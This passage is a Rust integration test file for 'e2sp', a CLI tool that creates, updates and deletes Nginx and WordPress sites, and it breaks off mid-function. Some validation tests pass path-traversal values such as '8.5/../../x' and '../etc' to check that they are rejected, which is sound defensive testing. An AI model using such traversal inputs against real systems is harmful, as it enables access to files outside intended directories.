// This file contains integration tests for the CLI tool, ensuring that all commands work as expected.

/// Root-test gates shared with the unit tests (`tests/support/mod.rs`).
mod support;

#[cfg(test)]
mod tests {
    use super::support::{
        AcmeFault, CHALLENGE_PARENT, CHALLENGE_ROOT, INSTALLED_ACME, LETS_ENCRYPT_HOST, StalledCa,
        WithoutChallengeDir, addresses_of, challenge_tokens, db_client, e2e_image_or_skip,
        fake_acme_or_skip, fake_or_pebble_acme_or_skip, in_e2e_image, in_pebble_image,
        only_loopback, pebble_acme_or_skip, print_skip, reload_completely, remove_test_path,
        root_test_lock, wait_for_pending_reloads, write_executable,
    };
    use predicates::prelude::*;

    const TEST_DOMAIN: &str = "test.e2e.rocketlabsqa.ovh";
    const INVALID_DOMAIN: &str = "invalid_domain";

    // Create a macro to wrap the binary name
    macro_rules! cmd {
        () => {
            assert_cmd::cargo::cargo_bin_cmd!("e2sp")
        };
    }

    // ===== Basic CLI Tests =====

    #[test]
    fn test_no_args_shows_help() {
        let mut cmd = cmd!();
        cmd.assert()
            .failure()
            .stderr(predicate::str::contains("Usage:"));
    }

    #[test]
    fn test_help_flag() {
        let mut cmd = cmd!();
        cmd.arg("--help");
        cmd.assert()
            .success()
            .stdout(predicate::str::contains(
                "CLI tool for managing Nginx sites",
            ))
            .stdout(predicate::str::contains("spawn"))
            .stdout(predicate::str::contains("delete"))
            .stdout(predicate::str::contains("deactivate"))
            .stdout(predicate::str::contains("activate"));
    }

    #[test]
    fn test_version_flag() {
        let mut cmd = cmd!();
        cmd.arg("--version");
        cmd.assert()
            .success()
            .stdout(predicate::str::contains(env!("CARGO_PKG_VERSION")));
    }

    /// The not-root banner repeats the command line; a program path that is
    /// not UTF-8 must not crash it.
    #[test]
    fn test_privilege_banner_survives_a_non_utf8_program_path() {
        use std::os::unix::ffi::OsStrExt;
        use std::os::unix::process::CommandExt;
        if is_running_as_root() {
            return; // No banner as root.
        }
        let mut command = std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"));
        command.arg0(std::ffi::OsStr::from_bytes(b"/opt/\xff/e2sp"));
        assert_cmd::Command::from_std(command)
            .args(["delete", TEST_DOMAIN])
            .assert()
            .code(1)
            .stdout(predicate::str::contains(format!(
                "/opt/\u{fffd}/e2sp delete {TEST_DOMAIN}"
            )))
            .stdout(predicate::str::contains("Learn more"));
    }

    // ===== Spawn Command Tests =====

    #[test]
    fn test_spawn_site_basic_requires_privileges() {
        let mut cmd = cmd!();
        cmd.arg("spawn").arg(TEST_DOMAIN);

        if !is_running_as_root() {
            // Without root: expect privilege error
            cmd.assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else {
            // Would spawn a real site: see the `_as_root` test (P6.8 block).
            root_branch_moved("test_spawn_site_basic_requires_privileges");
        }
    }

    #[test]
    fn test_spawn_site_with_valid_domain() {
        let mut cmd = cmd!();
        cmd.arg("spawn").arg(TEST_DOMAIN).arg("--no-wp");

        if !is_running_as_root() {
            cmd.assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else {
            // Would spawn a real site: see the `_as_root` test (P6.8 block).
            root_branch_moved("test_spawn_site_with_valid_domain");
        }
    }

    #[test]
    fn test_spawn_invalid_domain_with_and_without_root() {
        let mut cmd = cmd!();
        cmd.arg("spawn").arg(INVALID_DOMAIN);

        if !is_running_as_root() {
            // Without root: fails with privilege error first
            cmd.assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else {
            // With root: should fail with domain validation error
            cmd.assert()
                .failure()
                .stderr(predicate::str::contains("Invalid site name"));
        }
    }

    /// Uppercase site names and `delete --force` parse (clap exits 2 on a
    /// parse error) and reach the privilege gate. Root: the real flows run
    /// as the P6.6 `test_guard_*_as_root` container tests.
    #[test]
    fn test_uppercase_site_name_and_delete_force_reach_privilege_gate() {
        if is_running_as_root() {
            root_branch_moved("test_uppercase_site_name_and_delete_force_reach_privilege_gate");
            return;
        }
        for args in [
            &["delete", "Example.COM"][..],
            &["delete", "Example.COM", "--force"],
            &["deactivate", "EXAMPLE.com"],
            &["activate", "EXAMPLE.com"],
            &["update", "Example.Com", "--wp"],
            &["spawn", "Example.Com", "--no-wp"],
        ] {
            cmd!()
                .args(args)
                .assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        }
    }

    #[test]
    fn test_delete_site_behavior() {
        let mut cmd = cmd!();
        cmd.arg("delete").arg(TEST_DOMAIN);

        if !is_running_as_root() {
            cmd.assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else {
            // `delete` reaches acme.sh: see test_delete_site_behavior_as_root.
            root_branch_moved("test_delete_site_behavior");
        }
    }

    #[test]
    fn test_update_requires_privileges() {
        let mut cmd = cmd!();
        cmd.arg("update").arg(TEST_DOMAIN).arg("--wp");

        if !is_running_as_root() {
            // Without root: must fail with the privilege error, like every other
            // state-mutating command.
            cmd.assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else {
            // Would update a real site if it existed: see the `_as_root` test
            // (P6.8 block).
            root_branch_moved("test_update_requires_privileges");
        }
    }

    // Better lifecycle test that handles both privilege scenarios
    #[test]
    fn test_complete_lifecycle() {
        use std::time::{SystemTime, UNIX_EPOCH};

        let timestamp = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_secs();

        let test_site = format!("test-{}.e2e.rocketlabsqa.ovh", timestamp);

        if !is_running_as_root() {
            // Test that all commands fail with privilege error
            let mut spawn_cmd = cmd!();
            spawn_cmd.arg("spawn").arg(&test_site).arg("--no-wp");
            spawn_cmd
                .assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));

            let mut delete_cmd = cmd!();
            delete_cmd.arg("delete").arg(&test_site);
            delete_cmd
                .assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else {
            // `delete` reaches acme.sh: see test_complete_lifecycle_as_root.
            root_branch_moved("test_complete_lifecycle");
        }
    }

    // Test specifically for SSL with acme.sh check
    #[test]
    fn test_ssl_requires_acme_sh() {
        let mut cmd = cmd!();
        cmd.arg("spawn").arg(TEST_DOMAIN).arg("--ssl");

        if !is_running_as_root() {
            // Without root: privilege error comes first
            cmd.assert()
                .failure()
                .code(1)
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
        } else if !has_acme_sh() {
            // With root but no acme.sh: should fail with acme.sh error
            cmd.assert()
                .failure()
                .stdout(predicate::str::contains("acme.sh"));
        } else {
            // Would request a real cert: see test_ssl_requires_acme_sh_as_root.
            root_branch_moved("test_ssl_requires_acme_sh");
        }
    }

    // ===== Spawn --php Tests =====
    // clap validates `--php` before main() reaches the privilege gate, so
    // invalid values exit 2 even without root.

    #[test]
    fn test_spawn_php_non_numeric_rejected_before_privilege_gate() {
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--php", "abc"]);
        cmd.assert()
            .failure()
            .code(2)
            .stderr(predicate::str::contains("invalid value 'abc'"))
            .stderr(predicate::str::contains("--php"))
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED").not());
    }

    #[test]
    fn test_spawn_php_patch_version_rejected() {
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--php", "8.5.1"]);
        cmd.assert()
            .failure()
            .code(2)
            .stderr(predicate::str::contains("invalid value '8.5.1'"));
    }

    #[test]
    fn test_spawn_php_path_injection_rejected() {
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--php", "8.5/../../x"]);
        cmd.assert().failure().code(2);
    }

    #[test]
    fn test_spawn_php_missing_value_rejected() {
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--php"]);
        cmd.assert().failure().code(2);
    }

    #[test]
    fn test_spawn_help_documents_php_flag_and_default() {
        let mut cmd = cmd!();
        cmd.args(["spawn", "--help"]);
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("--php <VERSION>"))
            .stdout(predicate::str::contains("default: 8.5"))
            .stdout(predicate::str::contains("--php 8.3"));
    }

    #[test]
    fn test_spawn_valid_php_reaches_privilege_gate() {
        if is_running_as_root() {
            return; // Covered by the #[ignore]d root test below.
        }
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--php", "8.3"]);
        cmd.assert()
            .failure()
            .code(1)
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
    }

    /// Spawns a static site on PHP-FPM 8.3 for real (e2e image, or a
    /// disposable QA VM: see README "Development").
    /// Succeeds only with a live php8.3-fpm socket; otherwise it must fail with
    /// the preflight message and leave nothing behind. Only ever touches its
    /// own `root-*.e2sp.test` name, and refuses to run if any of its state
    /// exists ([`LifecycleCleanup::fresh`]).
    #[test]
    #[ignore]
    fn test_spawn_with_php_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-php-spawn.e2sp.test");
        let conf = life.site.conf();
        let out = cmd!()
            .args(["spawn", life.site.0, "--no-wp", "--php", "8.3"])
            .output()
            .unwrap();
        life.delete_site = out.status.success();
        if out.status.success() {
            let content = std::fs::read_to_string(&conf).unwrap();
            assert!(content.contains("php8.3-fpm.sock"));
            assert!(!content.contains("php8.5-fpm.sock"));
        } else {
            let stderr = String::from_utf8_lossy(&out.stderr);
            assert!(stderr.contains("PHP-FPM 8.3 is not available"), "{stderr}");
            assert!(!std::path::Path::new(&conf).exists());
        }
    }

    /// Runs e2sp with a file size limit of `blocks` × 512 bytes, so a write
    /// stops halfway for real, as on a full disk (with SIGXFSZ ignored it fails
    /// with `EFBIG`).
    fn e2sp_with_file_limit(blocks: u32, args: &[&str]) -> std::process::Output {
        std::process::Command::new("sh")
            .args([
                "-c",
                r#"trap '' XFSZ && ulimit -f "$1" && shift && exec "$@""#,
            ])
            .args(["sh", &blocks.to_string(), env!("CARGO_BIN_EXE_e2sp")])
            .args(args)
            .output()
            .unwrap()
    }

    /// A config write that fails halfway for real (file size limit of 512
    /// bytes, as on a full disk) leaves no truncated config: nginx stays valid
    /// and the same spawn works afterwards.
    #[test]
    #[ignore]
    fn test_spawn_failed_config_write_leaves_nothing_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-partial-conf.e2sp.test");
        let out = e2sp_with_file_limit(1, &["spawn", life.site.0, "--no-wp"]);
        life.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains(&format!("Cannot write to '{}'", life.site.conf())),
            "{stderr}"
        );
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        assert!(nginx_config_ok());

        life.spawn(&["--no-wp"]);
        life.delete();
    }

    /// The 4 KiB limit lets the config through but not the 13 KB default page:
    /// the site is kept (exit 0) with a warning and without a partial page.
    #[test]
    #[ignore]
    fn test_spawn_failed_index_write_warns_and_keeps_the_site_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-no-index.e2sp.test");
        let out = e2sp_with_file_limit(8, &["spawn", life.site.0, "--no-wp"]);
        life.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(out.status.success(), "{stderr}");
        assert!(
            stderr.contains("Warning: the default page was not created")
                && stderr.contains(&format!("{}/index.html", life.site.root())),
            "{stderr}"
        );
        assert_eq!(std::fs::read_dir(life.site.root()).unwrap().count(), 0);
        assert!(std::path::Path::new(&life.site.conf()).exists());
        life.delete();
    }

    /// Without `CAP_CHOWN` root cannot hand the new site directory over: the
    /// rollback must remove that directory too.
    #[test]
    #[ignore]
    fn test_spawn_failed_chown_removes_the_site_directory_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-no-chown.e2sp.test");
        let out = std::process::Command::new("setpriv")
            .args(["--bounding-set=-chown", "--inh-caps=-chown"])
            .arg(env!("CARGO_BIN_EXE_e2sp"))
            .args(["spawn", life.site.0, "--no-wp"])
            .output()
            .unwrap();
        life.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("Failed to set Sites directory ownership"),
            "{stderr}"
        );
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    // ===== update --php =====

    #[test]
    fn test_update_php_invalid_value_rejected_before_privilege_gate() {
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--php", "bad"]);
        cmd.assert()
            .failure()
            .code(2)
            .stderr(predicate::str::contains("invalid value 'bad'"));
    }

    #[test]
    fn test_update_php_patch_version_rejected() {
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--php", "8.5.1"]);
        cmd.assert().failure().code(2);
    }

    #[test]
    fn test_update_php_missing_value_rejected() {
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--php"]);
        cmd.assert().failure().code(2);
    }

    #[test]
    fn test_update_help_documents_php_flag_without_default() {
        let mut cmd = cmd!();
        cmd.args(["update", "--help"]);
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("--php <VERSION>"))
            .stdout(predicate::str::contains("--php 8.5"))
            .stdout(predicate::str::contains("[default:").not());
    }

    #[test]
    fn test_update_valid_php_reaches_privilege_gate() {
        if is_running_as_root() {
            return; // Covered by the #[ignore]d root test below.
        }
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--php", "8.3"]);
        cmd.assert()
            .failure()
            .code(1)
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"));
    }

    /// Spawns a static site on PHP-FPM 8.1 (legacy-style), switches it to
    /// 8.5 with `update --php 8.5`, then checks `update --php 9.9` fails without
    /// touching the file. Needs php8.1-fpm and php8.5-fpm (e2e image or a
    /// disposable QA VM); with a socket missing, the matching preflight
    /// error is asserted instead. Only ever touches its own `root-*.e2sp.test`
    /// name, and refuses to run if any of its state exists.
    #[test]
    #[ignore]
    fn test_update_php_as_root() {
        let _root = root_test_lock();
        const DOMAIN: &str = "root-php-update.e2sp.test";
        let mut life = LifecycleCleanup::fresh(DOMAIN);
        let conf = life.site.conf();
        let spawned = cmd!()
            .args(["spawn", DOMAIN, "--no-wp", "--php", "8.1"])
            .output()
            .unwrap();
        life.delete_site = spawned.status.success();
        if !spawned.status.success() {
            let stderr = String::from_utf8_lossy(&spawned.stderr);
            assert!(stderr.contains("PHP-FPM 8.1 is not available"), "{stderr}");
            life.site.assert_fresh();
            return;
        }

        let before = std::fs::read_to_string(&conf).unwrap();
        let switched = cmd!()
            .args(["update", DOMAIN, "--php", "8.5"])
            .output()
            .unwrap();
        let after = std::fs::read_to_string(&conf).unwrap();
        if switched.status.success() {
            assert!(after.contains("php8.5-fpm.sock"));
            assert!(!after.contains("php8.1-fpm.sock"));
        } else {
            let stderr = String::from_utf8_lossy(&switched.stderr);
            assert!(stderr.contains("PHP-FPM 8.5 is not available"), "{stderr}");
            assert_eq!(after, before);
        }

        let unavailable = cmd!()
            .args(["update", DOMAIN, "--php", "9.9"])
            .output()
            .unwrap();
        assert_eq!(unavailable.status.code(), Some(1));
        let stderr = String::from_utf8_lossy(&unavailable.stderr);
        assert!(stderr.contains("PHP-FPM 9.9 is not available"), "{stderr}");
        assert_eq!(std::fs::read_to_string(&conf).unwrap(), after);
    }

    // ===== spawn --setup =====

    #[test]
    fn test_spawn_setup_conflicts_with_no_wp() {
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--setup", "--no-wp"]);
        cmd.assert()
            .failure()
            .code(2)
            .stderr(predicate::str::contains("--setup"))
            .stderr(predicate::str::contains("--no-wp"))
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED").not());
    }

    #[test]
    fn test_spawn_help_documents_setup_flag() {
        let mut cmd = cmd!();
        cmd.args(["spawn", "--help"]);
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("--setup"))
            .stdout(predicate::str::contains("WP-CLI"))
            .stdout(predicate::str::contains(
                "--setup       # Create a fully installed",
            ));
    }

    /// The privilege gate runs before the WP-CLI check, so a non-root user
    /// gets the privilege message, never WP-CLI install instructions.
    #[test]
    fn test_spawn_setup_requires_privileges_before_wp_cli_check() {
        if is_running_as_root() {
            return; // Covered by the #[ignore]d root test below.
        }
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--setup"]);
        cmd.assert()
            .failure()
            .code(1)
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"))
            .stderr(predicate::str::contains("WP-CLI").not());
    }

    // ===== spawn --setup --profile =====

    #[test]
    fn test_spawn_profile_requires_setup() {
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--profile", "qa"]);
        cmd.assert()
            .failure()
            .code(2)
            .stderr(predicate::str::contains("--setup"))
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED").not());
    }

    #[test]
    fn test_spawn_profile_rejects_invalid_name() {
        for bad in ["QA", "-x", "a/b", "../etc", ""] {
            let mut cmd = cmd!();
            cmd.args(["spawn", TEST_DOMAIN, "--setup", &format!("--profile={bad}")]);
            cmd.assert()
                .failure()
                .code(2)
                .stderr(predicate::str::contains(
                    "profile name: must be 1-32 characters",
                ))
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED").not());
        }
    }

    #[test]
    fn test_spawn_help_documents_profile_flag() {
        let mut cmd = cmd!();
        cmd.args(["spawn", "--help"]);
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("--profile <NAME>"))
            .stdout(predicate::str::contains("/etc/e2sp/config.toml"))
            .stdout(predicate::str::contains("--setup --profile qa"));
    }

    /// `spawn --help` and `update --help` say WordPress installs read the
    /// config file's download mirror and that a broken file blocks them.
    #[test]
    fn test_help_documents_the_download_mirror() {
        for (args, blocks) in [
            (
                ["spawn", "--help"],
                "a broken file (insecure, invalid TOML, refused URL) blocks it",
            ),
            (
                ["update", "--help"],
                "a broken file blocks it before any step",
            ),
        ] {
            cmd!()
                .args(args)
                .assert()
                .success()
                .stdout(predicate::str::contains(
                    "[wordpress] download_url in /etc/e2sp/config.toml",
                ))
                .stdout(predicate::str::contains(blocks));
        }
    }

    /// The privilege gate runs before the config file is read.
    #[test]
    fn test_spawn_profile_requires_privileges_before_loading_config() {
        if is_running_as_root() {
            return; // Root reaches the WP-CLI and config checks instead.
        }
        let mut cmd = cmd!();
        cmd.args(["spawn", TEST_DOMAIN, "--setup", "--profile", "qa"]);
        cmd.assert()
            .failure()
            .code(1)
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"))
            .stderr(predicate::str::contains("setup profile").not());
    }

    /// Sandbox prefix of `utils::wp_cli::sandbox_prefix`, mirrored here
    /// because integration tests cannot import the binary crate's constants
    /// (`RUNUSER_BIN`, `WEB_SERVER_USER`, `ENV_BIN`, `WP_CLI_STATE_DIR`, …).
    const WP_SANDBOX_PREFIX: [&str; 13] = [
        "/usr/sbin/runuser",
        "-u",
        "www-data",
        "--",
        "/usr/bin/env",
        "-i",
        "PATH=/usr/local/bin:/usr/bin:/bin",
        "HOME=/var/cache/e2sp/wp-cli/home",
        "WP_CLI_CACHE_DIR=/var/cache/e2sp/wp-cli/cache",
        "WP_CLI_CONFIG_PATH=/dev/null",
        "WP_CLI_DISABLE_AUTO_CHECK_UPDATE=1",
        "WP_CLI_FORCE_USER_LOGIN=1",
        "WP_CLI_PACKAGES_DIR=/dev/null/packages",
    ];

    /// PHP CLI e2sp uses for a site on the default PHP-FPM version
    /// (`PHP_CLI_DIR` + `php<DEFAULT_PHP_VERSION>`).
    const DEFAULT_PHP_CLI: &str = "/usr/bin/php8.5";

    /// Runs `wp <args>` against `root` exactly as e2sp does: as www-data with
    /// a cleared env, the version-matched PHP CLI, cwd `/` and no packages.
    fn wp_as_web_user(root: &str, args: &[&str]) -> std::process::Output {
        let (program, prefix) = WP_SANDBOX_PREFIX.split_first().unwrap();
        std::process::Command::new(program)
            .args(prefix)
            .args([DEFAULT_PHP_CLI, "/usr/local/bin/wp"])
            .arg(format!("--path={root}"))
            .arg("--skip-packages")
            .args(args)
            .current_dir("/")
            .output()
            .unwrap()
    }

    /// Spawns a WordPress site with `--setup` for real. Needs WP-CLI at
    /// /usr/local/bin/wp (root-owned, 0755) and php8.5-cli/-mysql (e2e image
    /// or a disposable QA VM). Only ever touches its own `root-*.e2sp.test`
    /// name, and refuses to run if any of its state exists.
    #[test]
    #[ignore]
    fn test_spawn_setup_as_root() {
        let _root = root_test_lock();
        const DOMAIN: &str = "root-setup-spawn.e2sp.test";
        let mut life = LifecycleCleanup::fresh(DOMAIN);
        let root = life.site.root();
        let stdout = life.spawn(&["--setup"]);
        assert!(
            stdout.contains(&format!("Login:    http://{DOMAIN}/wp-admin")),
            "{stdout}"
        );
        assert!(stdout.contains("User:     test"), "{stdout}");
        assert!(stdout.contains("(generated; shown only once"), "{stdout}");
        let password = stdout
            .lines()
            .find_map(|l| l.trim_start().strip_prefix("Password: "))
            .and_then(|rest| rest.split_whitespace().next())
            .expect("password line");
        assert_eq!(password.len(), 24, "{password}");
        assert_eq!(stdout.matches(password).count(), 1, "password printed once");

        assert!(
            wp_as_web_user(&root, &["core", "is-installed"])
                .status
                .success()
        );
        let get = |name: &str| {
            let o = wp_as_web_user(&root, &["option", "get", name]);
            String::from_utf8_lossy(&o.stdout).trim().to_string()
        };
        assert_eq!(get("blog_public"), "0");
        assert_eq!(get("permalink_structure"), "/%postname%/");
        assert_eq!(get("timezone_string"), "UTC");
        assert_eq!(get("siteurl"), format!("http://{DOMAIN}"));
    }

    // ===== update --setup =====

    #[test]
    fn test_update_help_documents_setup_flag() {
        let mut cmd = cmd!();
        cmd.args(["update", "--help"]);
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("--setup"))
            .stdout(predicate::str::contains("WP-CLI"))
            .stdout(predicate::str::contains("--wp --setup"));
    }

    /// The privilege gate runs before the WP-CLI check, so a non-root user
    /// gets the privilege message, never WP-CLI install instructions.
    #[test]
    fn test_update_setup_requires_privileges_before_wp_cli_check() {
        if is_running_as_root() {
            return; // Covered by the #[ignore]d root test below.
        }
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--setup"]);
        cmd.assert()
            .failure()
            .code(1)
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"))
            .stderr(predicate::str::contains("WP-CLI").not());
    }

    // ===== update --setup --profile =====

    #[test]
    fn test_update_profile_requires_setup() {
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--wp", "--profile", "qa"]);
        cmd.assert()
            .failure()
            .code(2)
            .stderr(predicate::str::contains("--setup"))
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED").not());
    }

    #[test]
    fn test_update_profile_rejects_invalid_name() {
        for bad in ["QA", "-x", "a/b", "../etc", ""] {
            let mut cmd = cmd!();
            cmd.args([
                "update",
                TEST_DOMAIN,
                "--setup",
                &format!("--profile={bad}"),
            ]);
            cmd.assert()
                .failure()
                .code(2)
                .stderr(predicate::str::contains(
                    "profile name: must be 1-32 characters",
                ))
                .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED").not());
        }
    }

    #[test]
    fn test_update_help_documents_profile_flag() {
        let mut cmd = cmd!();
        cmd.args(["update", "--help"]);
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("--profile <NAME>"))
            .stdout(predicate::str::contains("/etc/e2sp/config.toml"))
            .stdout(predicate::str::contains("--setup --profile qa"));
    }

    /// The privilege gate runs before the config file is read.
    #[test]
    fn test_update_profile_requires_privileges_before_loading_config() {
        if is_running_as_root() {
            return; // Root reaches the WP-CLI and config checks instead.
        }
        let mut cmd = cmd!();
        cmd.args(["update", TEST_DOMAIN, "--setup", "--profile", "qa"]);
        cmd.assert()
            .failure()
            .code(1)
            .stdout(predicate::str::contains("ELEVATED PRIVILEGES REQUIRED"))
            .stderr(predicate::str::contains("setup profile").not());
    }

    /// Turns a static site into an installed WordPress site with
    /// `update --wp --setup`, then checks `update --setup` refuses the
    /// installed site. Also checks `update --setup` refuses the static site
    /// first (no `wp-config.php`). Needs WP-CLI at /usr/local/bin/wp
    /// (root-owned, 0755) and php8.5-fpm/-cli/-mysql (e2e image or a
    /// disposable QA VM). Only ever touches its own `root-*.e2sp.test` name,
    /// and refuses to run if any of its state exists.
    #[test]
    #[ignore]
    fn test_update_wp_setup_as_root() {
        let _root = root_test_lock();
        const DOMAIN: &str = "root-setup-update.e2sp.test";
        let mut life = LifecycleCleanup::fresh(DOMAIN);
        let root = life.site.root();
        life.spawn(&["--no-wp"]);

        let static_site = cmd!().args(["update", DOMAIN, "--setup"]).output().unwrap();
        assert_eq!(static_site.status.code(), Some(1));
        let stderr = String::from_utf8_lossy(&static_site.stderr);
        assert!(
            stderr.contains("✗ not a WordPress site (use --wp --setup)"),
            "{stderr}"
        );

        let out = cmd!()
            .args(["update", DOMAIN, "--wp", "--setup"])
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(!stdout.contains("installation wizard"), "{stdout}");
        assert!(
            stdout.contains(&format!("Login:    http://{DOMAIN}/wp-admin")),
            "{stdout}"
        );
        assert!(stdout.contains("(generated; shown only once"), "{stdout}");
        assert!(
            wp_as_web_user(&root, &["core", "is-installed"])
                .status
                .success()
        );
        let get = |name: &str| {
            let o = wp_as_web_user(&root, &["option", "get", name]);
            String::from_utf8_lossy(&o.stdout).trim().to_string()
        };
        assert_eq!(get("blog_public"), "0");
        assert_eq!(get("permalink_structure"), "/%postname%/");
        assert_eq!(get("siteurl"), format!("http://{DOMAIN}"));

        let again = cmd!().args(["update", DOMAIN, "--setup"]).output().unwrap();
        assert_eq!(again.status.code(), Some(1));
        let stderr = String::from_utf8_lossy(&again.stderr);
        assert!(stderr.contains("already installed"), "{stderr}");
        assert_eq!(get("siteurl"), format!("http://{DOMAIN}"));
    }

    // ===== BEGIN P6.3: SSL flows against the fake acme.sh (Docker e2e) =====
    // Self-contained block (helpers + tests): keep additions from other phases
    // outside it. The tests need the e2sp e2e image (docker/README.md), where
    // /usr/local/bin/acme.sh is docker/common/fake-acme.sh: it issues
    // self-signed certs offline. Anywhere else (e.g. a QA VM with the real
    // acme.sh) they print a SKIPPED line and return, so they never request a
    // real certificate. Inside the image (`E2SP_E2E=1`) a missing or broken
    // fake fails them instead, so the suite cannot pass by skipping. The gates
    // live in tests/support/mod.rs; tests with `fake_or_pebble_acme_or_skip`
    // also run with the real acme.sh against Pebble.

    /// Where acme.sh (and the fake) keep per-domain state for root.
    const ACME_HOME: &str = "/root/.acme.sh";

    /// Env var the fake reads to inject a failure (`issue` or `install`).
    const FAKE_ACME_FAIL_ENV: &str = "E2SP_FAKE_ACME_FAIL";

    /// Paths and names e2sp (and acme.sh) derive from an SSL test domain.
    struct SslTestSite(&'static str);

    impl SslTestSite {
        /// Active nginx config file.
        fn conf(&self) -> String {
            format!("/etc/nginx/conf.d/{}.conf", self.0)
        }

        /// Site root (document root, HTTP-01 webroot).
        fn root(&self) -> String {
            format!("/var/www/html/{}", self.0)
        }

        /// Directory acme.sh installs the key/fullchain into.
        fn ssl_root(&self) -> String {
            format!("/etc/nginx/ssl/{}", self.0)
        }

        /// acme.sh's own state directory (ECC layout).
        fn acme_dir(&self) -> String {
            format!("{ACME_HOME}/{}_ecc", self.0)
        }

        /// acme.sh's domain conf: present while the cert is tracked for renewal.
        fn acme_conf(&self) -> String {
            format!("{}/{}.conf", self.acme_dir(), self.0)
        }

        /// e2sp's database name (`create_db_name`).
        fn db_name(&self) -> String {
            format!("wp_{}", self.0.replace(['.', '-'], "_"))
        }

        /// Every e2sp artefact of this site that exists (files, dirs, DB).
        /// acme.sh's state is excluded: e2sp only unregisters the domain
        /// (checked separately), it never deletes acme.sh's files.
        fn site_leftovers(&self) -> Vec<String> {
            let conf = self.conf();
            let mut found: Vec<String> = [
                conf.clone(),
                format!("{conf}.deactivated"),
                self.root(),
                self.ssl_root(),
            ]
            .into_iter()
            .filter(|p| std::path::Path::new(p).exists())
            .collect();
            if database_exists(&self.db_name()) {
                found.push(format!("database {}", self.db_name()));
            }
            found
        }

        /// Panics unless nothing of this site exists yet, acme.sh state
        /// included, so a test never adopts (and later deletes) foreign state.
        fn assert_fresh(&self) {
            let mut found = self.site_leftovers();
            if std::path::Path::new(&self.acme_dir()).exists() {
                found.push(self.acme_dir());
            }
            assert!(
                found.is_empty(),
                "{found:?} already exist; run `e2sp delete {0}` and remove {1} first",
                self.0,
                self.acme_dir()
            );
        }
    }

    /// Returns whether database `name` exists (asks the server over the socket).
    /// Panics if the server cannot be queried, so "absent" is never assumed.
    fn database_exists(name: &str) -> bool {
        let out = db_client()
            .args(["-N", "-e"])
            .arg(format!(
                "SELECT 1 FROM information_schema.schemata WHERE schema_name = '{name}'"
            ))
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        !out.stdout.is_empty()
    }

    /// Part of e2sp's warning when the REVOKE after a `DROP DATABASE` failed.
    const REVOKE_FAILED: &str = "revoking its grant failed";

    /// Returns whether `mysql.db` holds the `wordpress@localhost` grant on
    /// database `name`. Panics if the server cannot be queried.
    fn wordpress_grant_exists(name: &str) -> bool {
        let out = db_client()
